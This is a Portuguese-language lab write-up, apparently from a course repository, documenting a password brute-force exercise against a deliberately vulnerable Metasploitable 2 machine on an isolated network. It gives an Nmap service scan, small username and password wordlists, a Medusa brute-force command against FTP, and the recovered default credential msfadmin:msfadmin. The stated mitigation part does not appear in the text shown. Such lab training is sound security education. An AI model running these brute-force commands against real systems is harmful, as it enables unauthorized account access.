# Simulação de Ataques de Força Bruta e Mitigação com Kali Linux e Medusa

> **Aviso Legal:** Este projeto foi desenvolvido exclusivamente para fins educacionais e de auditoria de segurança em um ambiente de laboratório isolado e controlado, nenhuma técnica aqui descrita deve ser utilizada contra sistemas sem autorização explícita.

## Sobre o Projeto
Este repositório documenta o desafio prático proposto pela **DIO (Digital Innovation One)** com o objetivo de explorar, simular e documentar ataques de força bruta (*Brute Force*) e *Password Spraying* utilizando a ferramenta **Medusa** no **Kali Linux** contra ambientes intencionalmente vulneráveis (**Metasploitable 2** e **DVWA**), além de propor medidas efetivas de defesa e mitigação.

---

## Arquitetura do Laboratório

O ambiente foi virtualizado no **Oracle VM VirtualBox** utilizando uma rede isolada (**Host-Only Adapter**) para garantir que todo o tráfego de ataque permanecesse restrito às máquinas virtuais.

| Máquina Virtual | Sistema Operacional | Papel no Cenário | Endereço IP (Exemplo) |
| :--- | :--- | :--- | :--- |
| **Atacante** | Kali Linux | Auditoria e execução dos testes | `192.168.10.21` |
| **Alvo** | Metasploitable 2 | Servidor vulnerável (FTP, Web/DVWA, SMB) | `192.168.10.18` |


##  Reconhecimento Inicial (Nmap)
### Alcançando a Máquina Vulnerável no Metasploitable 2
Antes de iniciar os testes de credenciais, foi realizada uma varredura de portas e serviços ativos no alvo: 

```bash
Comando utilizado:
nmap -sV -p 21,80,139,445 192.168.10.18

Resultados:
Porta 21/tcp: vsftpd 2.3.4 (FTP)

Porta 80/tcp: Apache httpd (Hospedando o DVWA)

Portas 139/445/tcp: Samba smbd (SMB)
```

# Criação das Wordlists

Para otimizar o tempo de execução no laboratório, foram criadas listas personalizadas na pasta /wordlists:
```bash
usuarios.txt
```
Contém usuários padrão e comuns (msfadmin, admin, user, root, service).

Comando: 
```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```
```bash
senhas.txt
```
Contém senhas fracas e padrões (msfadmin, admin, 123456, password, toor)
```bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```
# Cenários de Ataque Executados
Força Bruta no Serviço FTP
O protocolo FTP transmite dados em texto claro e, quando mal configurado, permite múltiplas tentativas consecutivas de autenticação sem bloqueio.

Comando utilizado:
```bash
medusa -h 192.168.10.18 -U users.txt -P pass.txt -M ftp -t 4
```

-h: IP do host alvo.

-U -P: Caminhos para as wordlists de usuários e senhas.

-M ftp: Módulo correspondente ao serviço alvo.

-t 4: Define 4 threads simultâneas para agilizar o teste

# Validação:

Após identificar a credencial válida **(msfadmin:msfadmin)**, o acesso foi validado conectando-se diretamente via cliente FTP:
comando: 
```bash
ftp 192.168.10.18

```
